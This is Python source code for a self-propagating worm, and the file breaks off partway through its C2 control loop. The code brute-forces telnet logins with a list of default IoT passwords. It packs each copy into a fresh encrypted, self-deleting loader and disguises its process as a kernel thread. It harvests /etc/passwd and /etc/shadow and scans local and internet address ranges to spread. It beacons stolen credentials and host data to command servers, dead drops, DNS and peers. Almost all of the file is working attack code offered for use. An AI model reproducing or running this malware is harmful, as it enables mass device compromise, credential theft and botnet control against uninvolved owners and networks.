#!/usr/bin/env python3
"""Worm core. One self-contained file, stdlib only, Python 3.9+.

The stub around it decrypts the source, deletes the file and exec()s it, so
after start nothing of the worm is on disk: state lives in RAM, the only
file is the artifact in tmpfs while it loads.

Kill chain: interface recon -> telnet default creds -> fileless drop ->
credential harvesting -> lateral movement -> signed beacon -> modules.

The source is also the packing template: every infection is rebuilt with a
fresh key, nonce, junk code and body hash, so artifact hashes never repeat.
"""
import argparse
import asyncio
import base64
import ctypes
import fcntl
import getpass
import gzip
import hashlib
import hmac
import ipaddress
import json
import os
import platform
import random
import re
import secrets
import signal
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.request
import zlib
from collections import deque
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

VERSION = "1.0"
MAGIC = b"WRM1\n"
SPLIT = b"\n\x00\n"
WINDOW = 900
UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/119.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
]
DEFAULT_PORTS = [23, 2323]
DEFAULT_CREDS = [
    ("root", "root"), ("admin", "admin"), ("root", "xc3511"), ("admin", "12345"),
    ("root", ""), ("admin", ""), ("root", "pass"), ("admin", "password"),
    ("root", "vizxv"), ("admin", "admin123"), ("root", "admin"), ("admin", "888888"),
    ("root", "12345"), ("admin", "1234"), ("root", "default"), ("admin", "111111"),
    ("user", "user"), ("support", "support"), ("guest", "guest"), ("admin", "123456"),
    ("admin", "cam"), ("admin", "abc123"), ("root", "toor"), ("admin", "12345678"),
    ("default", "default"), ("root", "111111"), ("admin", "admin1234"),
]
DISGUISES = ["kworker/0:1", "kworker/1:2", "ksoftirqd/0", "migration/1",
             "rcu_sched", "kthreadd", "jbd2/sda1-8", "watchdog/0"]
FILES_OF_INTEREST = ["/etc/passwd", "/etc/hostname", "/etc/os-release",
                     "/etc/config/account", "/etc/mtab", "/proc/loadavg"]
MAX_RESULT = 4000


# --- tiny helpers ---------------------------------------------------------

def rnd(n=6):
    return secrets.token_hex(max(1, n // 2))[:n]


def slug(value, limit=48):
    return re.sub(r"[^A-Za-z0-9_.:-]+", "_", str(value))[:limit] or "x"


def log_path_name(site):
    return ".w-" + slug(site, 40)


class AppError(Exception):
    pass


# --- polymorphic packer ---------------------------------------------------

def keystream(key, nonce, size):
    out = bytearray()
    counter = 0
    while len(out) < size:
        block = hashlib.sha256(key + nonce + counter.to_bytes(4, "big")).digest()
        out += block
        counter += len(block)
    return bytes(out[:size])


def xor(data, key, nonce):
    return bytes(a ^ b for a, b in zip(data, keystream(key, nonce, len(data))))


STUB = '''#!/usr/bin/env python3
# @NOTE@
import base64, hashlib, json, os, sys, zlib

_K = bytes.fromhex("@KEY@")
_N = bytes.fromhex("@NONCE@")
_B = base64.b64decode("""@BODY@""")
_S = "@SHA@"
_M = b"WRM1\\n"
@JUNK@
def _dec(_b):
    _o = bytearray(len(_b))
    _i = 0
    while _i < len(_b):
        _h = hashlib.sha256(_K + _N + _i.to_bytes(4, "big")).digest()
        for _j in range(len(_h)):
            if _i + _j >= len(_b):
                break
            _o[_i + _j] = _b[_i + _j] ^ _h[_j]
        _i += len(_h)
    return bytes(_o)

def _run():
    try:
        _raw = zlib.decompress(_dec(_B))
    except zlib.error:
        return 2
    if not _raw.startswith(_M):
        return 3
    if hashlib.sha256(_raw).hexdigest() != _S:
        return 4
    _head, _, _src = _raw.partition(b"\\n\\x00\\n")
    _cfg = json.loads(_head[len(_M):].decode())
    _path = os.path.abspath(__file__)
    try:
        os.unlink(_path)
    except OSError:
        pass
    _g = {"__name__": "__main__", "__file__": _path, "_CFG": _cfg, "_SRC": _src}
    exec(compile(_src, "<wrm>", "exec"), _g)
    return 0

sys.exit(_run())
'''


def _junk(rng, count=3):
    lines = []
    alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
    for _ in range(count):
        name = "_" + "".join(rng.choice(alphabet) for _ in range(rng.randint(5, 9)))
        a, b, c = rng.randint(2, 97), rng.randint(2, 97), rng.randint(2, 251)
        lines.append(f"def {name}(_x, _y={b}):\n"
                     f"    _z = (_x * _y + {a}) ^ {c}\n"
                     f"    return _z % 253\n")
    return "\n".join(lines)


def pack(source, cfg, seed=None):
    """Build a fresh artifact: new key, nonce, junk and checksum every call."""
    rng = random.Random(seed) if seed is not None else random.SystemRandom()
    key = bytes(rng.randrange(256) for _ in range(24))
    nonce = os.urandom(12)
    body = (MAGIC + json.dumps(cfg, sort_keys=True, separators=(",", ":")).encode()
            + SPLIT + source)
    blob = xor(zlib.compress(body, 9), key, nonce)
    stub = (STUB.replace("@NOTE@", "build " + rnd(8))
            .replace("@KEY@", key.hex())
            .replace("@NONCE@", nonce.hex())
            .replace("@BODY@", base64.b64encode(blob).decode())
            .replace("@SHA@", hashlib.sha256(body).hexdigest())
            .replace("@JUNK@", _junk(rng)))
    return stub.encode()


def build_cfg(base, **over):
    cfg = dict(base)
    cfg["parent"] = over.pop("parent", "")
    cfg["created"] = int(time.time())
    cfg["build"] = rnd(8)
    for key in ("targets", "site", "tag", "once", "foreground"):
        cfg.pop(key, None)
    cfg.update(over)
    cfg["c2"] = list(cfg.get("c2") or [])
    random.shuffle(cfg["c2"])
    return cfg


def spawn_cfg(cfg, parent):
    base = {k: getattr(cfg, k) for k in (
        "id", "c2", "dd", "dns", "ports_spec", "asns", "internet",
        "interval", "spread_interval", "concurrency", "probe_timeout",
        "max_hosts", "max_creds", "persist", "subnet")}
    return build_cfg(base, secret=cfg.secret.hex(), parent=parent,
                     ports=cfg.ports_spec)


# --- fixed config ---------------------------------------------------------

class Config:
    def __init__(self, built, args):
        self.secret = bytes.fromhex(built["secret"]) if built.get("secret") \
            else secrets.token_bytes(16)
        self.id = str(built.get("id") or rnd(12))
        self.site = slug(args.site or built.get("site")
                         or f"{socket.gethostname()}:{os.getpid()}")
        self.tag = slug(args.tag or (self.site + "-" + rnd(4)))
        self.parent = slug(args.parent or built.get("parent") or "", 64)
        self.c2 = [u.rstrip("/") for u in (built.get("c2") or []) if u]
        self.dd = [u for u in (built.get("dd") or []) if u]
        self.dns = (built.get("dns") or "").strip(".")
        self.ports = expand_int(built.get("ports") or DEFAULT_PORTS, 1, 65535) or DEFAULT_PORTS
        self.asns = [str(a) for a in (built.get("asns") or [])]
        self.internet = int(built.get("internet") or 0)
        self.interval = clamp(int(built.get("interval") or 45), 5, 3600)
        self.spread_interval = clamp(int(built.get("spread_interval") or 900), 60, 86400)
        self.concurrency = clamp(int(built.get("concurrency") or 96), 1, 512)
        self.probe_timeout = clamp(float(built.get("probe_timeout") or 2.0), 0.3, 20)
        self.max_hosts = clamp(int(built.get("max_hosts") or 512), 1, 65535)
        self.max_creds = clamp(int(built.get("max_creds") or 8), 1, 40)
        self.persist = bool(built.get("persist", True))
        self.ports_spec = built.get("ports") or ""
        self.targets = args.targets or built.get("targets") or ""
        self.subnet = args.subnet or built.get("subnet") or ""
        self.once = bool(args.once)
        self.no_spread = bool(args.no_spread)
        self.foreground = bool(args.foreground)
        self.takeover = bool(args.takeover)
        self.nonces = RecentSet(1024)
        self.cmds = RecentSet(1024)
        self.started = time.time()
        self.log = ""
        self.root = ""
        for url in self.c2 + self.dd:
            if not re.match(r"https?://", url):
                raise AppError("bad url: " + url)


class RecentSet:
    def __init__(self, limit):
        self.limit = limit
        self.order = deque()
        self.items = set()
        self.lock = threading.Lock()

    def add(self, item):
        with self.lock:
            if item in self.items:
                return
            self.items.add(item)
            self.order.append(item)
            while len(self.order) > self.limit:
                self.items.discard(self.order.popleft())

    def __contains__(self, item):
        with self.lock:
            return item in self.items


def clamp(value, low, high):
    return max(low, min(value, high))


def expand_int(spec, low, high):
    if isinstance(spec, (list, tuple)):
        items = spec
    else:
        items = re.split(r"[,\s;]+", str(spec))
    out = []
    for item in items:
        item = str(item).strip()
        if not item:
            continue
        if "-" in item:
            a, _, b = item.partition("-")
            try:
                out.extend(range(int(a), int(b) + 1))
            except ValueError:
                continue
        elif item.isdigit():
            out.append(int(item))
    return [p for p in dict.fromkeys(out) if low <= p <= high]


# --- logging / stealth ----------------------------------------------------

LOG_HANDLE = None


def log(line):
    global LOG_HANDLE
    text = f"{time.strftime('%H:%M:%S')} {line}"
    try:
        if LOG_HANDLE:
            LOG_HANDLE.write(text + "\n")
            LOG_HANDLE.flush()
        else:
            sys.stderr.write(text + "\n")
    except OSError:
        pass


def runtime_dir():
    for base in ("/dev/shm", tempfile.gettempdir(), os.getcwd()):
        if os.path.isdir(base) and os.access(base, os.W_OK):
            path = os.path.join(base, ".wrm")
            try:
                os.makedirs(path, mode=0o700, exist_ok=True)
                return path
            except OSError:
                continue
    raise AppError("no writable runtime dir")


def daemonize(logfile):
    if os.fork() > 0:
        os._exit(0)
    os.setsid()
    if os.fork() > 0:
        os._exit(0)
    os.chdir("/")
    os.umask(0o077)
    null = os.open(os.devnull, os.O_RDONLY)
    os.dup2(null, 0)
    out = os.open(logfile, os.O_WRONLY | os.O_CREAT | os.O_APPEND, 0o600)
    os.dup2(out, 1)
    os.dup2(out, 2)


def disguise(name):
    """Become kworker/0:1 in ps on Linux; elsewhere the name survives in argv."""
    try:
        ctypes.CDLL(None).prctl(15, name.encode()[:15], 0, 0, 0)
    except Exception:
        pass
    try:
        sys.argv[0] = "[" + name + "]"
    except Exception:
        pass


def acquire_lock(path):
    fd = os.open(path, os.O_CREAT | os.O_RDWR, 0o600)
    try:
        fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
    except OSError:
        os.close(fd)
        return None
    os.ftruncate(fd, 0)
    os.write(fd, str(os.getpid()).encode())
    return fd


def drop_self():
    path = os.path.abspath(__file__)
    if path.endswith(".py") or not path.startswith("/"):
        return
    try:
        os.unlink(path)
    except OSError:
        pass
    try:
        parent = os.path.dirname(path)
        if os.path.basename(parent) == ".wrm":
            os.rmdir(parent)
    except OSError:
        pass


# --- host facts -----------------------------------------------------------

def host_ip():
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(1)
        sock.connect(("8.8.8.8", 80))
        ip = sock.getsockname()[0]
        sock.close()
        return ip
    except OSError:
        try:
            return socket.gethostbyname(socket.gethostname())
        except OSError:
            return "127.0.0.1"


def host_facts():
    return {
        "host": socket.gethostname()[:64],
        "os": platform.platform()[:120],
        "arch": platform.machine()[:24],
        "py": platform.python_version(),
        "user": getpass.getuser()[:32],
        "uid": os.geteuid(),
        "ip": host_ip(),
        "cpu": os.cpu_count() or 1,
    }


def campaign_id(secret):
    seed = (host_facts()["host"] + ":" + secret.hex()).encode()
    return hashlib.sha1(seed).hexdigest()[:12]


# --- credentials ----------------------------------------------------------

class Vault:
    """Default list plus what the campaign has already harvested."""

    def __init__(self):
        self.wins = []
        self.found = []
        self.lock = threading.Lock()

    def add_win(self, user, password):
        pair = (user, password)
        with self.lock:
            if pair in self.wins:
                self.wins.remove(pair)
            self.wins.insert(0, pair)

    def add_user(self, user):
        if not user or user.startswith("#"):
            return
        pair = (user, user)
        with self.lock:
            if pair not in self.found:
                self.found.append(pair)

    def order(self):
        with self.lock:
            seen, out = set(), []
            for pair in self.wins + DEFAULT_CREDS + self.found:
                if pair not in seen:
                    seen.add(pair)
                    out.append(pair)
            return out

    def pairs(self):
        with self.lock:
            return list(self.wins)


# --- signed transport -----------------------------------------------------

def canonical(obj):
    return json.dumps(obj, sort_keys=True, separators=(",", ":")).encode()


def sign(secret, obj):
    return hmac.new(secret, canonical(obj), hashlib.sha256).hexdigest()


def http(url, data=None, timeout=8.0, key=None, meta=None):
    headers = {"User-Agent": random.choice(UA_POOL), "Accept": "*/*"}
    headers.update(meta or {})
    body = None
    if data is not None:
        body = json.dumps(data, separators=(",", ":")).encode()
        headers["Content-Type"] = "application/json"
        if key:
            headers["X-Sig"] = hmac.new(key, body, hashlib.sha256).hexdigest()
    req = urllib.request.Request(url, body, headers)
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return resp.read()


def envelope(raw, cfg):
    obj = json.loads(raw)
    body = obj.get("body") or {}
    got = obj.get("sig") or ""
    if not hmac.compare_digest(got, sign(cfg.secret, body)):
        raise AppError("bad signature")
    try:
        stamp = int(body.get("ts", 0))
    except (TypeError, ValueError):
        raise AppError("bad ts")
    if abs(time.time() - stamp) > WINDOW:
        raise AppError("stale envelope")
    nonce = str(body.get("nonce") or "")
    if not nonce or nonce in cfg.nonces:
        raise AppError("replay")
    cfg.nonces.add(nonce)
    return body


# --- scanner --------------------------------------------------------------

def parse_host_specs(spec, ports):
    out = []
    for item in re.split(r"[,\s]+", spec.strip()):
        if not item:
            continue
        if "/" in item:
            try:
                net = ipaddress.ip_network(item, strict=False)
            except ValueError:
                continue
            if net.num_addresses <= 1024:
                hosts = [str(a) for a in net.hosts()]
            else:
                hosts = [str(net.network_address + random.randrange(1, net.num_addresses))
                         for _ in range(1024)]
            out += [(ip, p) for ip in hosts for p in ports]
            continue
        ip, _, port = item.partition(":")
        try:
            ipaddress.ip_address(ip)
        except ValueError:
            continue
        out += [(ip, int(port))] if port.isdigit() else [(ip, p) for p in ports]
    return out


def arp_neighbours():
    out = []
    try:
        if os.path.exists("/proc/net/arp"):
            with open("/proc/net/arp") as handle:
                for line in handle.readlines()[1:]:
                    parts = line.split()
                    if len(parts) > 3 and parts[3] != "00:00:00:00:00:00":
                        out.append(parts[0])
        else:
            text = subprocess.run(["arp", "-an"], capture_output=True, text=True,
                                  timeout=4).stdout
            out += re.findall(r"\(([\d.]+)\)", text)
    except (OSError, subprocess.SubprocessError):
        pass
    return out


def local_specs(cfg):
    own = host_ip()
    specs = []
    if cfg.subnet:
        specs.append(cfg.subnet)
    elif own != "127.0.0.1":
        specs.append(str(ipaddress.ip_network(own + "/24", strict=False)))
    else:
        specs.append("127.0.0.0/29")
    specs += arp_neighbours()
    if cfg.internet and cfg.asns:
        specs += internet_specs(cfg, cfg.internet)
    pairs = parse_host_specs(",".join(specs), cfg.ports)
    return [(ip, port) for ip, port in pairs
            if f"{ip}:{port}" != cfg.site and not ip.startswith("0.")]


def internet_specs(cfg, count):
    prefixes = []
    for asn in cfg.asns[:6]:
        url = ("https://stat.ripe.net/data/announced-prefixes/data.json"
               f"?resource=AS{asn}")
        try:
            data = json.loads(http(url, timeout=10))
            prefixes += [row["prefix"] for row in data["data"]["prefixes"]]
        except Exception as exc:
            log(f"ripe AS{asn}: {type(exc).__name__}")
    out, seen = [], set()
    for _ in range(len(prefixes) * 8):
        if len(out) >= count or not prefixes:
            break
        try:
            net = ipaddress.ip_network(random.choice(prefixes), strict=False)
        except ValueError:
            continue
        if net.version != 4 or net.num_addresses < 16:
            continue
        ip = str(net.network_address + random.randrange(1, net.num_addresses - 1))
        if ip not in seen:
            seen.add(ip)
            out.append(ip)
    return out


async def probe(ip, port, sem, timeout):
    async with sem:
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(ip, port), timeout)
        except (OSError, asyncio.TimeoutError):
            return None
        writer.close()
        try:
            await writer.wait_closed()
        except OSError:
            pass
        return ip, port


# --- telnet ---------------------------------------------------------------

IAC = re.compile(rb"\xff[\xfb-\xfe].|[\xff]")
PROMPT_HEAD = re.compile(r"^(?:[^\s]{0,48}[$#]\s*)+")
PROMPT_TAIL = re.compile(r"(?:[^\s]{0,48}[$#]\s*)+$")


def clean_telnet(data):
    return IAC.sub(b"", data).decode("utf-8", "replace")


class Telnet:
    def __init__(self, host, port, timeout=5.0, sock=None):
        self.sock = sock or socket.create_connection((host, port), timeout)
        self.sock.settimeout(timeout)
        self.buf = ""

    def _answer(self, chunk):
        reply = bytearray()
        i = 0
        while i < len(chunk):
            if chunk[i] != 255:
                i += 1
                continue
            if i + 1 >= len(chunk):
                break
            cmd = chunk[i + 1]
            if cmd == 250:
                end = chunk.find(b"\xff\xf0", i + 2)
                i = end + 2 if end >= 0 else len(chunk)
                continue
            if cmd in (251, 252) and i + 2 < len(chunk):
                reply += bytes((255, 253 if cmd == 251 else 254, chunk[i + 2]))
                i += 3
                continue
            if cmd in (253, 254) and i + 2 < len(chunk):
                reply += bytes((255, 251 if cmd == 253 else 252, chunk[i + 2]))
                i += 3
                continue
            i += 2
        if reply:
            try:
                self.sock.sendall(bytes(reply))
            except OSError:
                pass

    def _pump(self, timeout):
        try:
            chunk = self.sock.recv(2048)
        except (socket.timeout, OSError):
            return False
        if not chunk:
            return False
        self._answer(chunk)
        self.buf += clean_telnet(chunk)
        if len(self.buf) > 65536:
            self.buf = self.buf[-32768:]
        return True

    def read_until(self, pattern, timeout):
        rx = re.compile(pattern, re.I | re.M)
        end = time.time() + timeout
        while time.time() < end:
            match = rx.search(self.buf)
            if match:
                return self.buf[:match.end()]
            self._pump(max(0.05, min(0.5, end - time.time())))
        return self.buf

    def send(self, text):
        self.sock.sendall(text.encode())

    def run(self, command, timeout=8.0):
        mark = "w" + rnd(6)
        start, stop = "__" + mark + "s__", "__" + mark + "e__"
        self.buf = ""
        self.send(f"echo {start}\r\n")
        self.send(command + "\r\n")
        self.send(f"echo {stop} $?\r\n")
        self.read_until(re.escape(stop) + r" \d+", timeout)
        out = self.buf
        i = out.find(start)
        j = out.find(stop, i + 1)
        if i < 0 or j < 0:
            return out[-2000:]
        seg = out[i + len(start):j].replace("\r", "")
        lines = []
        for line in seg.split("\n"):
            if line.rstrip().endswith(command) or line.strip() in (start, stop):
                continue
            if line.startswith("echo " + stop):
                continue
            line = PROMPT_TAIL.sub("", PROMPT_HEAD.sub("", line)).rstrip()
            if line.strip() and line.strip() not in (start, stop):
                lines.append(line)
        return "\n".join(lines).strip("\n ")

    def login(self, user, password):
        self.buf = ""
        page = self.read_until(r"(?:login|username)\s*:\s*|[#$]\s*$", 6)
        if re.search(r"[#$]\s*$", page):
            return True
        if not re.search(r"(?:login|username)\s*:\s*", page, re.I):
            self.send("\r\n")
            page += self.read_until(r"(?:login|username)\s*:\s*|[#$]\s*$", 2)
        if not re.search(r"(?:login|username)\s*:\s*", page, re.I):
            return False
        self.send(user + "\r\n")
        step = self.read_until(r"assword\s*:\s*|[#$]\s*$|incorrect|denied", 5)
        if re.search(r"assword\s*:", step, re.I):
            self.send(password + "\r\n")
            step = self.read_until(r"[#$]\s*$|incorrect|denied|failed", 6)
        elif not re.search(r"[#$]\s*$", step):
            return False
        if re.search(r"incorrect|denied|failed|login\s*:", step, re.I) \
                and not re.search(r"[#$]\s*$", step):
            return False
        self.buf = ""
        self.send("PS1=; export PS1; stty -echo 2>/dev/null; true\r\n")
        time.sleep(0.3)
        self.buf = ""
        probe_out = self.run("id -u 2>/dev/null || id 2>/dev/null || echo ?", 6)
        return bool(re.search(r"\d", probe_out))

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def find_python(shell):
    for name in ("python3", "python"):
        path = shell.run(f"command -v {name} 2>/dev/null", 5).strip().splitlines()
        for candidate in path:
            candidate = candidate.strip()
            if not candidate.startswith("/"):
                continue
            major = shell.run(
                f"{candidate} -c 'import sys;print(sys.version_info[0])' 2>&1",
                5).strip()
            if major == "3":
                return candidate
    return ""


def writable_dir(shell):
    for directory in ("/dev/shm", "/tmp", "/var/tmp"):
        found = shell.run(f"[ -d {directory} ] && [ -w {directory} ] && echo {directory}", 4)
        if directory in found:
            return directory
    return ""


def upload(shell, blob, python, directory):
    name = ".w" + rnd(6)
    staged = f"{directory}/{name}.b64"
    target = f"{directory}/{name}"
    shell.run(f": > {staged}", 5)
    encoded = base64.b64encode(blob).decode()
    for i in range(0, len(encoded), 480):
        shell.run(f"printf '%s' '{encoded[i:i + 480]}' >> {staged}", 12)
    decoder = (f"{python} -c \"import base64;"
               f"d=open('{staged}','rb').read();"
               f"open('{target}','wb').write(base64.b64decode(d))\"")
    shell.run(decoder, 25)
    got = shell.run(f"wc -c < {target}", 6)
    if str(len(blob)) not in got:
        return None
    shell.run(f"rm -f {staged}", 4)
    return target


def digest_check(shell, path):
    for tool, args in (("sha256sum", ""), ("shasum", "-a 256"), ("md5sum", "")):
        if not shell.run(f"command -v {tool}", 3).strip():
            continue
        out = shell.run(f"{tool} {args} {path} 2>/dev/null", 8).split()
        return out[0] if out else ""
    return ""


def process_runs(shell, site):
    pattern = f"--site {site}"
    for ps in ("ps auxww", "ps w", "ps"):
        out = shell.run(f"{ps} 2>/dev/null | grep -F -- '{pattern}' | grep -v grep", 6)
        if out.strip():
            return True
    return False


# --- C2 client ------------------------------------------------------------

class Client:
    def __init__(self, cfg, vault):
        self.cfg = cfg
        self.vault = vault
        self.peers = []
        self.peers_lock = threading.Lock()
        self.results = []
        self.results_lock = threading.Lock()
        self.hits = []
        self.hits_lock = threading.Lock()
        self.stats = {"probed": 0, "open": 0, "infected": 0, "failed": 0}
        self.failed = 0
        self.last_envelope = b""

    def remember_peers(self, items):
        valid = []
        own_port = self.cfg.site.rpartition(":")[2]
        for item in items or []:
            item = str(item)
            ip, _, port = item.partition(":")
            try:
                ipaddress.ip_address(ip)
                int(port)
            except (ValueError, TypeError):
                continue
            if item != self.cfg.site and not (ip == host_ip() and port == own_port):
                valid.append(item)
        with self.peers_lock:
            self.peers = list(dict.fromkeys((self.peers + valid)))[:64]

    def peer_list(self, port):
        with self.peers_lock:
            peers = list(self.peers)
        if port:
            peers.insert(0, f"{host_ip()}:{port}")
        return list(dict.fromkeys(peers))[:32]
    def add_result(self, module, value):
        with self.results_lock:
            self.results.append({"m": module, "r": str(value)[:MAX_RESULT]})
            self.results = self.results[-32:]

    def take_results(self):
        with self.results_lock:
            out, self.results = self.results, []
        return out

    def add_hit(self, row):
        with self.hits_lock:
            self.hits.append(row)
            self.hits = self.hits[-64:]

    def take_hits(self):
        with self.hits_lock:
            out, self.hits = self.hits, []
        return out

    def restore(self, body):
        with self.hits_lock:
            self.hits = (list(body.get("found") or []) + self.hits)[-64:]
        with self.results_lock:
            self.results = (list(body.get("results") or []) + self.results)[-32:]


class PeerHandler(BaseHTTPRequestHandler):
    worm = None

    def log_message(self, *args):
        pass

    def do_GET(self):
        if self.path.startswith("/pull"):
            raw = self.worm.client.last_envelope
            if not raw:
                self.send_error(503, "no envelope yet")
                return
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)
            return
        body = json.dumps({"id": self.worm.cfg.id, "site": self.worm.cfg.site,
                           "v": VERSION}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


def beacon_body(cfg, client, port):
    return {
        "v": VERSION,
        "id": cfg.id,
        "site": cfg.site,
        "tag": cfg.tag,
        "parent": cfg.parent,
        "ts": int(time.time()),
        "nonce": rnd(16),
        "uptime": int(time.time() - cfg.started),
        "info": host_facts(),
        "peers": client.peer_list(port),
        "found": client.take_hits(),
        "creds": client.vault.pairs()[:8],
        "results": client.take_results(),
        "stats": client.stats,
        "build": cfg.build,
    }


def poll(cfg, client, port):
    """Try C2, then dead drops, DNS and peers. Returns a verified body."""
    errors = []
    body = beacon_body(cfg, client, port)
    for base in cfg.c2:
        try:
            raw = http(base + "/beacon", body, timeout=8, key=cfg.secret)
            client.last_envelope = raw
            return envelope(raw, cfg)
        except Exception as exc:
            errors.append(f"c2 {base}: {type(exc).__name__} {exc}")
    for url in cfg.dd:
        try:
            raw = http(url, timeout=8)
            client.last_envelope = raw
            return envelope(raw, cfg)
        except Exception as exc:
            errors.append(f"dd: {type(exc).__name__}")
    if cfg.dns:
        try:
            name = f"{cfg.id}.{cfg.dns}"
            out = subprocess.run(["dig", "+short", "TXT", name], capture_output=True,
                                 text=True, timeout=6).stdout
            text = "".join(re.findall(r'"([^"]*)"', out)) or out.strip().strip('"')
            raw = base64.b64decode(text)
            client.last_envelope = raw
            return envelope(raw, cfg)
        except Exception as exc:
            errors.append(f"dns: {type(exc).__name__}")
    with client.peers_lock:
        peers = list(client.peers)
    for peer in peers[:8]:
        try:
            raw = http(f"http://{peer}/pull", timeout=5)
            client.last_envelope = raw
            return envelope(raw, cfg)
        except Exception as exc:
            errors.append(f"peer {peer}: {type(exc).__name__}")
    client.restore(body)
    if errors:
        log("poll: " + "; ".join(errors[:3]))
    return None


# --- infection ------------------------------------------------------------

class Worm:
    def __init__(self, cfg):
        self.cfg = cfg
        self.vault = Vault()
        self.client = Client(cfg, self.vault)
        self.seen = set()
        self.seen_lock = threading.Lock()
        self.stop = asyncio.Event()
        self.lock_fd = None
        self.miner = Miner()
        self.source = SRC or read_own_source()
        self.peer_port = 0
        self.peer_server = None
        self.pending_exec = None
        self.pending_kill = False

    def mark(self, key):
        with self.seen_lock:
            if key in self.seen:
                return False
            self.seen.add(key)
            return True

    def child_cfg(self, parent):
        return spawn_cfg(self.cfg, parent)

    def start_peer(self):
        try:
            server = ThreadingHTTPServer(("0.0.0.0", 0), PeerHandler)
        except OSError as exc:
            log(f"peer bind: {exc}")
            return
        server.daemon_threads = True
        PeerHandler.worm = self
        self.peer_server = server
        self.peer_port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        log(f"peer on {self.peer_port}")

    async def scan(self, specs):
        pairs = []
        seen = set()
        for ip, port in specs:
            key = f"{ip}:{port}"
            if key != self.cfg.site and key not in seen:
                seen.add(key)
                pairs.append((ip, port))
        pairs = pairs[:self.cfg.max_hosts]
        log(f"scan {len(pairs)} endpoints")
        sem = asyncio.Semaphore(self.cfg.concurrency)
        jobs = [asyncio.create_task(probe(ip, port, sem, self.cfg.probe_timeout))
                for ip, port in pairs]
        found = []
        for task in asyncio.as_completed(jobs):
            self.client.stats["probed"] += 1
            hit = await task
            if hit:
                found.append(hit)
        self.client.stats["open"] += len(found)
        log(f"scan done, {len(found)} open")
        return found

    async def spread(self, pairs, width=16):
        sem = asyncio.Semaphore(width)
        jobs = []
        for ip, port in pairs:
            if not self.mark(f"{ip}:{port}"):
                continue
            jobs.append(asyncio.create_task(self.infect_one(ip, port, sem)))
        await asyncio.gather(*jobs)

    async def infect_one(self, ip, port, sem):
        async with sem:
            await asyncio.sleep(random.uniform(0, 0.4))
            try:
                verdict = await asyncio.to_thread(self.infect, ip, port)
            except Exception as exc:
                verdict = {"result": f"error {type(exc).__name__}: {exc}"}
            if verdict.get("result") == "infected":
                self.client.stats["infected"] += 1
                self.vault.add_win(verdict["user"], verdict["password"])
                self.client.add_hit(verdict)
                log(f"infected {ip}:{port} as {verdict['user']}")
            else:
                self.client.stats["failed"] += 1
                log(f"miss {ip}:{port}: {verdict.get('result', '?')[:80]}")

    def try_login(self, ip, port, user, password):
        shell = Telnet(ip, port, self.cfg.probe_timeout + 2)
        try:
            if not shell.login(user, password):
                shell.close()
                return None, ""
            uid = shell.run("id -u 2>/dev/null || id", 5).strip()
            return shell, uid
        except OSError:
            shell.close()
            return None, ""

    def infect(self, ip, port):
        site = f"{ip}:{port}"
        password = ""
        user = ""
        shell = None
        for user, password in self.vault.order()[:self.cfg.max_creds]:
            try:
                shell, uid = self.try_login(ip, port, user, password)
            except OSError as exc:
                return {"site": site, "result": f"connect {type(exc).__name__}"}
            if shell:
                break
        if not shell:
            return {"site": site, "result": "no creds"}

        base = {"site": site, "user": user, "password": password, "ip": ip,
                "port": port, "at": int(time.time())}
        try:
            uid = shell.run("id -u 2>/dev/null || id 2>/dev/null", 5).strip()
            base["uid"] = uid[:32]
            users = shell.run("cut -d: -f1 /etc/passwd 2>/dev/null | head -20", 6)
            for name in users.splitlines():
                self.vault.add_user(name.strip())
            if uid.strip().splitlines() and uid.strip().splitlines()[0].strip() == "0":
                base["shadow"] = shell.run("head -12 /etc/shadow 2>/dev/null", 6)[:1200]
            base["os"] = shell.run("uname -sr 2>/dev/null", 5).strip()[:100]

            if process_runs(shell, site):
                base["result"] = "already"
                return base

            python = find_python(shell)
            if not python:
                base["result"] = "no-python"
                return base
            directory = writable_dir(shell)
            if not directory:
                base["result"] = "no-tmpfs"
                return base

            child = self.child_cfg(site)
            blob = pack(self.source, child)
            artifact = upload(shell, blob, python, directory)
            if not artifact:
                base["result"] = "upload-failed"
                return base
            checksum = hashlib.sha256(blob).hexdigest()
            got = digest_check(shell, artifact)
            if got and got.lower() != checksum[:len(got)].lower() and got != checksum:
                base["result"] = "checksum-failed"
                return base

            line = (f"{python} -B {artifact} --tag {self.cfg.tag}-{rnd(4)} "
                    f"--site {site} --parent {host_ip()} "
                    f"</dev/null >/dev/null 2>&1 &")
            if shell.run("command -v nohup", 3).strip():
                line = "nohup " + line
            shell.run(line, 5)
            time.sleep(2.0)
            if process_runs(shell, site):
                base["result"] = "infected"
                return base
            dump = shell.run(f"{python} -B {artifact} --foreground --once --no-spread "
                             f"--site {site} 2>&1 | head -12", 20)
            base["result"] = "not-started"
            base["dump"] = dump[-800:]
            return base
        finally:
            shell.close()

    async def first_pass(self):
        specs = parse_host_specs(self.cfg.targets, self.cfg.ports) \
            if self.cfg.targets else local_specs(self.cfg)
        open_ports = await self.scan(specs)
        await self.spread(open_ports)

    async def spread_loop(self):
        while not self.stop.is_set():
            delay = self.cfg.spread_interval * random.uniform(0.85, 1.15)
            try:
                await asyncio.wait_for(self.stop.wait(), delay)
                return
            except asyncio.TimeoutError:
                pass
            try:
                await self.first_pass()
            except Exception as exc:
                log(f"spread loop: {type(exc).__name__}: {exc}")

    async def control(self):
        backoff = 0
        while not self.stop.is_set():
            try:
                body = await asyncio.to_thread(poll, self.cfg, self.client,
                                               self.peer_port)
            except Exception as exc:
